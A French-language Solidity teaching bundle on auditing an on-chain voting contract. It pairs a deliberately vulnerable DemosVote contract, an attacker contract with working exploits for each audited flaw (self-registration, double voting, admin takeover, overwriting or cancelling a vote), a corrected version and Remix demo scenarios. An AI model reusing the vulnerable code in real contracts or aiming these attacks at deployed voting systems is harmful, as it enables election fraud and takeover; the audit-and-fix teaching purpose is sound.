// SPDX-License-Identifier: MIT
pragma solidity =0.8.20;

// src/DemosVote_Attaquant.sol

/// @notice Fonctions communes aux deux versions (vulnérable et sécurisée).
///         Le même attaquant peut donc viser l'une ou l'autre (étapes 2 et 4).
interface IDemosVote {
    function administrateur() external view returns (address);
    function totalVotes() external view returns (uint);
    function creerScrutin(string memory question, string[] memory options, uint dureeHeures)
        external;
    function cloturerScrutin() external;
    function prolongerVote(uint nouvellesHeures) external;
    function inscrireElecteur(address compte) external;
    function desinscrireElecteur(address compte) external;
    function voter(uint indexOption) external;
    function obtenirResultat(uint indexOption) external view returns (uint);
    function modifierAdministrateur(address nouveauAdmin) external;
    function annulerScrutin() external;
}

/// @title DemosVote_Attaquant — une fonction d'attaque par faille de l'audit
/// @notice À déployer depuis un compte quelconque (PAS l'administrateur).
///         Sur DemosVote_vulnerable.sol chaque attaque réussit ;
///         sur DemosVote_Securise.sol chaque attaque échoue (revert).
contract DemosVote_Attaquant {
    IDemosVote public cible;
    address public proprietaire;

    constructor(address adresseCible) {
        cible = IDemosVote(adresseCible);
        proprietaire = msg.sender;
    }

    // --------------------------------------------------------------
    // F1 — Inscription sans contrôle d'accès
    // Objectif : s'inscrire soi-même et inscrire des électeurs fantômes
    // (plusieurs adresses contrôlées par la même personne = attaque Sybil).
    // --------------------------------------------------------------
    function attaqueF1_inscriptionFrauduleuse(address[] calldata fantomes) external {
        cible.inscrireElecteur(address(this));
        for (uint i = 0; i < fantomes.length; i++) {
            cible.inscrireElecteur(fantomes[i]);
        }
    }

    // --------------------------------------------------------------
    // F2 — Prolongation sans contrôle
    // Objectif : garder le vote ouvert indéfiniment (ou le rouvrir après la fin),
    // ou au contraire le fermer tout de suite avec nouvellesHeures = 0.
    // --------------------------------------------------------------
    function attaqueF2_prolonger(uint nouvellesHeures) external {
        cible.prolongerVote(nouvellesHeures);
    }

    // --------------------------------------------------------------
    // F3 — Désinscription par n'importe qui, même après le vote
    // Objectif 1 (censure) : supprimer un électeur honnête avant qu'il vote.
    // --------------------------------------------------------------
    function attaqueF3_desinscrireVictime(address victime) external {
        cible.desinscrireElecteur(victime);
    }

    // Objectif 2 (double vote) : voter, s'effacer, se réinscrire, revoter.
    // Le premier vote reste compté alors que le dossier de l'électeur a disparu.
    function attaqueF3_voterEffacerRevoter(uint option, uint repetitions) external {
        cible.inscrireElecteur(address(this));
        for (uint i = 0; i < repetitions; i++) {
            cible.voter(option);
            cible.desinscrireElecteur(address(this));
            cible.inscrireElecteur(address(this));
        }
    }

    // --------------------------------------------------------------
    // F4 — La réinscription remet aVote à false
    // Objectif : voter N fois avec une seule adresse, sans même se désinscrire.
    // --------------------------------------------------------------
    function attaqueF4_doubleVote(uint option, uint repetitions) external {
        for (uint i = 0; i < repetitions; i++) {
            cible.inscrireElecteur(address(this)); // remet aVote = false
            cible.voter(option);
        }
    }

    // --------------------------------------------------------------
    // F5 — Création / écrasement du scrutin par n'importe qui
    // Objectif : remplacer la question et les options d'un vote en cours.
    // --------------------------------------------------------------
    function attaqueF5_ecraserScrutin(
        string calldata question,
        string[] calldata options,
        uint dureeHeures
    ) external {
        cible.creerScrutin(question, options, dureeHeures);
    }

    // --------------------------------------------------------------
    // F6 — Réinitialisation incomplète
    // Objectif : remettre les compteurs à zéro en recréant le scrutin avec
    // les mêmes options ; totalVotes, lui, n'est pas remis à zéro.
    // --------------------------------------------------------------
    function attaqueF6_effacerResultats(string calldata question, string[] calldata options)
        external
    {
        cible.creerScrutin(question, options, 1);
    }

    // --------------------------------------------------------------
    // F7 — Clôture anticipée par n'importe qui (et répétable)
    // Objectif : arrêter le vote au moment où son option est en tête.
    // --------------------------------------------------------------
    function attaqueF7_cloturerMaintenant() external {
        cible.cloturerScrutin();
    }

    // --------------------------------------------------------------
    // F8 — Annulation par n'importe qui
    // Objectif : bloquer le vote (déni de service).
    // --------------------------------------------------------------
    function attaqueF8_annuler() external {
        cible.annulerScrutin();
    }

    // --------------------------------------------------------------
    // F9 — Prise de l'administration
    // Objectif : devenir administrateur (ou envoyer le rôle sur address(0)).
    // --------------------------------------------------------------
    function attaqueF9_prendreAdmin() external {
        cible.modifierAdministrateur(address(this));
    }

    // --------------------------------------------------------------
    // F10 — Paramètres non validés
    // Objectif : créer un scrutin sans option ; cloturerScrutin() échoue
    // ensuite pour toujours (lecture de options[0] hors limites).
    // --------------------------------------------------------------
    function attaqueF10_scrutinVide() external {
        string[] memory aucune = new string[](0);
        cible.creerScrutin("", aucune, 0);
    }

    // --------------------------------------------------------------
    // Attaque combinée (démonstration à l'oral)
    // L'attaquant prend l'administration, s'inscrit, vote 5 fois pour son
    // option, prolonge le vote puis le clôture quand ça l'arrange.
    // --------------------------------------------------------------
    function attaqueCombinee(uint option) external {
        cible.modifierAdministrateur(address(this));
        for (uint i = 0; i < 5; i++) {
            cible.inscrireElecteur(address(this));
            cible.voter(option);
        }
        cible.prolongerVote(24);
        cible.cloturerScrutin();
    }
}

// src/DemosVote_Securise.sol

/// @title DemosVote — version sécurisée
/// @notice Même fonctionnalités que DemosVote_vulnerable.sol (création d'un scrutin,
///         inscription des électeurs, vote unique, résultats publics, clôture à la date
///         prévue), mais chaque faille F1 à F13 de l'audit est corrigée.
///         Chaque correction est signalée par un commentaire [Fx].
/// @dev Les noms et signatures des fonctions publiques d'origine sont conservés, pour que
///      le même contrat d'attaque (DemosVote_Attaquant.sol) puisse viser les deux versions.
contract DemosVoteSecurise {
    // ==============================================
    //    STRUCTURES
    // ==============================================

    struct Scrutin {
        string question;
        string[] options;
        uint dateDebut;
        uint dateFin;
        bool estActif;
        address createur;
    }

    // [F3][F4] On ne stocke plus "aVote" comme un booléen effaçable :
    //          on retient le numéro du scrutin dans lequel l'électeur a voté.
    //          Ni l'inscription ni la désinscription ne touchent à ce champ,
    //          donc un vote ne peut jamais être "oublié".
    // [F12]    Le choix de l'électeur (voteChoisi) n'est plus gardé dans un état
    //          lisible directement par adresse (voir la limite F12 dans l'audit).
    struct Electeur {
        bool estInscrit;
        uint scrutinVote; // 0 = n'a voté dans aucun scrutin
    }

    // [F11] Résultat final figé au moment de la clôture.
    struct ResultatFinalScrutin {
        bool estClos;
        bool egalite;
        uint indexGagnant;
        uint nombreVotes;
    }

    // ==============================================
    //    CONSTANTES ([F10] bornes des paramètres)
    // ==============================================

    uint public constant MIN_OPTIONS = 2;
    uint public constant MAX_OPTIONS = 20; // évite une boucle trop coûteuse à la clôture (DoS)
    uint public constant DUREE_MAX = 30 days; // durée totale maximale d'un scrutin, prolongations comprises

    // ==============================================
    //    ÉTAT DU CONTRAT
    // ==============================================

    address public administrateur;
    address public administrateurPropose; // [F9] transfert en deux étapes

    uint public numeroScrutin; // [F5][F6] chaque scrutin a son numéro (1, 2, 3...)
    Scrutin public scrutin;
    bool public estAnnule;

    mapping(address => Electeur) public electeurs;

    // [F6] Résultats et total rangés par numéro de scrutin : un nouveau scrutin repart
    //      de zéro sans pouvoir effacer ni récupérer les voix d'un ancien scrutin.
    mapping(uint => mapping(uint => uint)) private votesParOption;
    mapping(uint => uint) private totalParScrutin;
    mapping(uint => ResultatFinalScrutin) public resultatsFinaux;

    // ==============================================
    //    ÉVÉNEMENTS ([F13] toutes les actions sensibles sont tracées)
    // ==============================================

    event ScrutinCree(string question, uint dateDebut, uint dateFin);
    event ElecteurInscrit(address compte);
    event ElecteurDesinscrit(address compte);
    event VoteExprime(address compte, uint indexOption);
    event VoteProlonge(uint ancienneDateFin, uint nouvelleDateFin);
    event ScrutinAnnule(uint numeroScrutin);
    event ResultatFinal(string gagnant, uint nombreVotes, bool egalite);
    event AdministrateurPropose(address actuel, address propose);
    event AdministrateurModifie(address ancien, address nouveau);

    // ==============================================
    //    MODIFICATEURS
    // ==============================================

    // [F1][F2][F3][F5][F8][F9] Le contrôle d'accès manquant dans tout le contrat.
    modifier onlyAdmin() {
        require(msg.sender == administrateur, "Reserve a l'administrateur");
        _;
    }

    // Vrai tant que le scrutin courant accepte des votes.
    function _voteOuvert() internal view returns (bool) {
        return scrutin.estActif && block.timestamp >= scrutin.dateDebut
            && block.timestamp <= scrutin.dateFin;
    }

    constructor() {
        administrateur = msg.sender;
    }

    // ==============================================
    //    CRÉATION ET GESTION DU SCRUTIN
    // ==============================================

    function creerScrutin(string memory question, string[] memory options, uint dureeHeures)
        public
        onlyAdmin // [F5] seule l'autorité administrative crée un scrutin
    {
        // [F5] Interdit d'écraser un scrutin en cours : il faut d'abord le clôturer
        //      (après sa date de fin) ou l'annuler.
        require(!scrutin.estActif, "Un scrutin est deja en cours");

        // [F10] Validation des paramètres
        require(bytes(question).length > 0, "Question vide");
        require(options.length >= MIN_OPTIONS, "Au moins 2 options");
        require(options.length <= MAX_OPTIONS, "Trop d'options");
        require(dureeHeures > 0, "Duree nulle");
        require(dureeHeures * 1 hours <= DUREE_MAX, "Duree trop longue");
        for (uint i = 0; i < options.length; i++) {
            require(bytes(options[i]).length > 0, "Option vide");
            for (uint j = 0; j < i; j++) {
                require(
                    keccak256(bytes(options[i])) != keccak256(bytes(options[j])),
                    "Option en double"
                );
            }
        }

        // [F6] Nouveau numéro de scrutin : compteurs, total et votes des électeurs
        //      repartent à zéro sans boucle de remise à zéro (et sans rien écraser).
        numeroScrutin += 1;
        estAnnule = false;

        scrutin.question = question;
        scrutin.options = options;
        scrutin.dateDebut = block.timestamp;
        scrutin.dateFin = block.timestamp + dureeHeures * 1 hours;
        scrutin.estActif = true;
        scrutin.createur = msg.sender;

        emit ScrutinCree(question, scrutin.dateDebut, scrutin.dateFin);
    }

    /// @notice Dépouillement final. Possible seulement APRÈS la date de fin, une seule fois.
    /// @dev Pas de onlyAdmin : une fois la date passée, n'importe qui peut déclencher la
    ///      clôture, le résultat est entièrement déterminé par les votes (clôture "automatique").
    function cloturerScrutin() public {
        // [F7] Plus de clôture anticipée, plus de double clôture.
        require(scrutin.estActif, "Le scrutin n'est pas actif");
        require(block.timestamp > scrutin.dateFin, "Le vote n'est pas termine");

        scrutin.estActif = false;

        // [F11] Gestion explicite de l'égalité et de l'absence de votes.
        uint n = numeroScrutin;
        uint indexGagnant = 0;
        uint maxVotes = 0;
        bool egalite = false;
        for (uint i = 0; i < scrutin.options.length; i++) {
            uint v = votesParOption[n][i];
            if (v > maxVotes) {
                maxVotes = v;
                indexGagnant = i;
                egalite = false;
            } else if (v == maxVotes) {
                egalite = true; // au moins deux options à égalité (ou aucun vote)
            }
        }

        resultatsFinaux[n] = ResultatFinalScrutin({
            estClos: true,
            egalite: egalite,
            indexGagnant: indexGagnant,
            nombreVotes: maxVotes
        });

        if (maxVotes == 0) {
            emit ResultatFinal("Aucun vote", 0, true);
        } else if (egalite) {
            emit ResultatFinal("Egalite", maxVotes, true);
        } else {
            emit ResultatFinal(scrutin.options[indexGagnant], maxVotes, false);
        }
    }

    /// @notice Ajoute des heures au scrutin en cours.
    function prolongerVote(uint nouvellesHeures) public onlyAdmin /* [F2] */ {
        // [F2] On ne peut prolonger que pendant le vote : impossible de rouvrir un vote
        //      terminé, de raccourcir le vote ou de le prolonger indéfiniment.
        require(_voteOuvert(), "Le vote n'est pas en cours");
        require(nouvellesHeures > 0, "Duree nulle");
        uint ancienneDateFin = scrutin.dateFin;
        uint nouvelleDateFin = ancienneDateFin + nouvellesHeures * 1 hours;
        require(nouvelleDateFin - scrutin.dateDebut <= DUREE_MAX, "Duree trop longue");

        scrutin.dateFin = nouvelleDateFin;
        emit VoteProlonge(ancienneDateFin, nouvelleDateFin);
    }

    // ==============================================
    //    INSCRIPTION DES ÉLECTEURS
    // ==============================================

    function inscrireElecteur(address compte) public onlyAdmin /* [F1] */ {
        require(compte != address(0), "Adresse nulle");
        require(!electeurs[compte].estInscrit, "Deja inscrit");
        // [F4] On ne remet plus aucun état de vote à zéro : scrutinVote est conservé.
        electeurs[compte].estInscrit = true;
        emit ElecteurInscrit(compte);
    }

    function desinscrireElecteur(address compte) public onlyAdmin /* [F3] */ {
        require(electeurs[compte].estInscrit, "Non inscrit");
        // [F3] Un électeur qui a déjà voté dans le scrutin en cours ne peut plus être
        //      désinscrit : son vote reste compté et son dossier reste cohérent.
        require(
            !(scrutin.estActif && electeurs[compte].scrutinVote == numeroScrutin),
            "A deja vote dans ce scrutin"
        );
        // [F3][F4] Plus de "delete" : seul estInscrit passe à faux, l'historique de vote reste.
        electeurs[compte].estInscrit = false;
        emit ElecteurDesinscrit(compte);
    }

    // ==============================================
    //    VOTE
    // ==============================================

    function voter(uint indexOption) public {
        require(scrutin.estActif, "Le scrutin n'est pas actif");
        require(block.timestamp >= scrutin.dateDebut, "Vote pas encore ouvert");
        require(block.timestamp <= scrutin.dateFin, "Vote ferme");
        require(electeurs[msg.sender].estInscrit, "Non inscrit");
        // [F3][F4] Le "a déjà voté" ne dépend plus d'un booléen qu'on peut effacer.
        require(electeurs[msg.sender].scrutinVote != numeroScrutin, "A deja vote");
        require(indexOption < scrutin.options.length, "Option invalide");

        // Effets avant tout (aucun appel externe ici, donc pas de ré-entrance possible)
        electeurs[msg.sender].scrutinVote = numeroScrutin;
        votesParOption[numeroScrutin][indexOption] += 1;
        totalParScrutin[numeroScrutin] += 1;

        // Transparence exigée par l'énoncé : l'historique des votes reste vérifiable.
        emit VoteExprime(msg.sender, indexOption);
    }

    // ==============================================
    //    CONSULTATION DES RÉSULTATS
    // ==============================================

    function obtenirResultat(uint indexOption) public view returns (uint) {
        return votesParOption[numeroScrutin][indexOption];
    }

    /// @notice Résultat d'un scrutin passé : rien n'est perdu quand un nouveau scrutin commence.
    function obtenirResultatScrutin(uint numero, uint indexOption) public view returns (uint) {
        return votesParOption[numero][indexOption];
    }

    /// @notice Total des voix du scrutin courant (remplace la variable publique d'origine).
    function totalVotes() public view returns (uint) {
        return totalParScrutin[numeroScrutin];
    }

    function aVote(address compte) public view returns (bool) {
        return numeroScrutin != 0 && electeurs[compte].scrutinVote == numeroScrutin;
    }

    function obtenirQuestion() public view returns (string memory) {
        return scrutin.question;
    }

    function obtenirOptions() public view returns (string[] memory) {
        return scrutin.options;
    }

    // ==============================================
    //    FONCTIONS ADMINISTRATEUR
    // ==============================================

    /// @notice Étape 1 du transfert : l'administrateur actuel propose un successeur.
    function modifierAdministrateur(address nouveauAdmin) public onlyAdmin /* [F9] */ {
        require(nouveauAdmin != address(0), "Adresse nulle");
        administrateurPropose = nouveauAdmin;
        emit AdministrateurPropose(administrateur, nouveauAdmin);
    }

    /// @notice Étape 2 : le successeur accepte. Évite de perdre l'administration
    ///         sur une adresse mal tapée.
    function accepterAdministration() public {
        require(msg.sender == administrateurPropose, "Pas l'administrateur propose");
        emit AdministrateurModifie(administrateur, msg.sender);
        administrateur = msg.sender;
        administrateurPropose = address(0);
    }

    function annulerScrutin() public onlyAdmin /* [F8] */ {
        require(scrutin.estActif, "Le scrutin n'est pas actif");
        // [F8] On ne peut pas "annuler" un vote déjà terminé pour cacher son résultat :
        //      après la date de fin, seule la clôture est possible.
        require(block.timestamp <= scrutin.dateFin, "Vote termine : cloturer");
        scrutin.estActif = false;
        estAnnule = true;
        emit ScrutinAnnule(numeroScrutin);
    }
}

// src/DemosVote_vulnerable.sol

contract DemosVote {
    // Structure d'un scrutin
    struct Scrutin {
        string question;
        string[] options;
        uint dateDebut;
        uint dateFin;
        bool estActif;
        address createur;
    }

    // Structure d'un électeur
    struct Electeur {
        bool estInscrit;
        bool aVote;
        uint voteChoisi;
    }

    // Structure des résultats
    struct Resultat {
        uint nombreVotes;
    }

    // Propriétés du contrat
    address public administrateur;
    Scrutin public scrutin;
    mapping(address => Electeur) public electeurs;
    mapping(uint => Resultat) public resultats;
    uint public totalVotes;

    // Événements
    event ScrutinCree(string question, uint dateDebut, uint dateFin);
    event ElecteurInscrit(address compte);
    event VoteExprime(address compte, uint indexOption);
    event ResultatFinal(string gagnant, uint nombreVotes);

    constructor() {
        administrateur = msg.sender;
    }

    // ==============================================
    //    CRÉATION ET GESTION DU SCRUTIN
    // ==============================================

    function creerScrutin(
        string memory question,
        string[] memory options,
        uint dureeHeures
    ) public {
        scrutin.question = question;
        scrutin.options = options;
        scrutin.dateDebut = block.timestamp;
        scrutin.dateFin = block.timestamp + dureeHeures * 1 hours;
        scrutin.estActif = true;
        scrutin.createur = msg.sender;

        // Initialisation des résultats à zéro
        for (uint i = 0; i < options.length; i++) {
            resultats[i].nombreVotes = 0;
        }

        emit ScrutinCree(question, scrutin.dateDebut, scrutin.dateFin);
    }

    function cloturerScrutin() public {
        scrutin.estActif = false;
        // Recherche du gagnant
        uint indexGagnant = 0;
        uint maxVotes = 0;
        for (uint i = 0; i < scrutin.options.length; i++) {
            if (resultats[i].nombreVotes > maxVotes) {
                maxVotes = resultats[i].nombreVotes;
                indexGagnant = i;
            }
        }
        emit ResultatFinal(scrutin.options[indexGagnant], maxVotes);
    }

    function prolongerVote(uint nouvellesHeures) public {
        scrutin.dateFin = block.timestamp + nouvellesHeures * 1 hours;
    }

    // ==============================================
    //    INSCRIPTION DES ÉLECTEURS
    // ==============================================

    function inscrireElecteur(address compte) public {
        electeurs[compte].estInscrit = true;
        electeurs[compte].aVote = false;
        emit ElecteurInscrit(compte);
    }

    function desinscrireElecteur(address compte) public {
        delete electeurs[compte];
    }

    // ==============================================
    //    DÉPOUILLEMENT DU VOTE
    // ==============================================

    function voter(uint indexOption) public {
        // Vérifications
        require(scrutin.estActif, "Le scrutin n'est pas actif");
        require(block.timestamp >= scrutin.dateDebut, "Vote pas encore ouvert");
        require(block.timestamp <= scrutin.dateFin, "Vote ferme");
        require(electeurs[msg.sender].estInscrit, "Non inscrit");
        require(!electeurs[msg.sender].aVote, "A deja vote");
        require(indexOption < scrutin.options.length, "Option invalide");

        // Enregistrement du vote
        electeurs[msg.sender].aVote = true;
        electeurs[msg.sender].voteChoisi = indexOption;

        // Comptage
        resultats[indexOption].nombreVotes += 1;
        totalVotes += 1;

        emit VoteExprime(msg.sender, indexOption);
    }

    // ==============================================
    //    CONSULTATION DES RÉSULTATS
    // ==============================================

    function obtenirResultat(uint indexOption) public view returns (uint) {
        return resultats[indexOption].nombreVotes;
    }

    function obtenirQuestion() public view returns (string memory) {
        return scrutin.question;
    }

    function obtenirOptions() public view returns (string[] memory) {
        return scrutin.options;
    }

    // ==============================================
    //    FONCTIONS ADMINISTRATEUR
    // ==============================================

    function modifierAdministrateur(address nouveauAdmin) public {
        administrateur = nouveauAdmin;
    }

    function annulerScrutin() public {
        scrutin.estActif = false;
    }
}

// src/DemosVote_ScenarioRemix.sol

/// @notice Lecture de la question en cours (présente dans les deux versions).
interface IQuestion {
    function obtenirQuestion() external view returns (string memory);
}

/// @title Scénario de démonstration pour Remix (aucune adresse à saisir)
/// @notice Au déploiement, le scénario :
///         1. déploie le contrat de vote (il en devient l'administrateur) ;
///         2. crée le scrutin « Qui sera delegue ? » (Alice, Bob, Carla) ;
///         3. s'inscrit comme électeur honnête et vote une fois pour Alice ;
///         4. déploie DemosVote_Attaquant en lui donnant l'adresse du contrat de vote.
///         Il suffit ensuite de cliquer sur les boutons dans Remix.
abstract contract ScenarioBase {
    IDemosVote public cible;
    DemosVote_Attaquant public attaquant;

    function _preparer(address adresseCible) internal {
        cible = IDemosVote(adresseCible);
        string[] memory options = new string[](3);
        options[0] = "Alice";
        options[1] = "Bob";
        options[2] = "Carla";
        cible.creerScrutin("Qui sera delegue ?", options, 24);
        cible.inscrireElecteur(address(this));
        cible.voter(0);
        attaquant = new DemosVote_Attaquant(adresseCible);
    }

    /// @notice F4 : l'attaquant se réinscrit et revote 10 fois pour Carla.
    function lancerAttaqueF4_doubleVote() external {
        attaquant.attaqueF4_doubleVote(2, 10);
    }

    /// @notice F5 : l'attaquant remplace la question et les options du vote en cours.
    function lancerAttaqueF5_ecraserScrutin() external {
        string[] memory options = new string[](2);
        options[0] = "Oui";
        options[1] = "Non";
        attaquant.attaqueF5_ecraserScrutin("Question du pirate", options, 1000);
    }

    function questionEnCours() external view returns (string memory) {
        return IQuestion(address(cible)).obtenirQuestion();
    }

    function voixAlice() external view returns (uint) {
        return cible.obtenirResultat(0);
    }

    function voixCarla() external view returns (uint) {
        return cible.obtenirResultat(2);
    }

    function totalDesVotes() external view returns (uint) {
        return cible.totalVotes();
    }
}

/// @notice Scénario sur le contrat d'origine : les attaques réussissent.
contract ScenarioVulnerable is ScenarioBase {
    constructor() {
        _preparer(address(new DemosVote()));
    }
}

/// @notice Même scénario sur la version sécurisée : les attaques sont rejetées.
contract ScenarioSecurise is ScenarioBase {
    constructor() {
        _preparer(address(new DemosVoteSecurise()));
    }
}
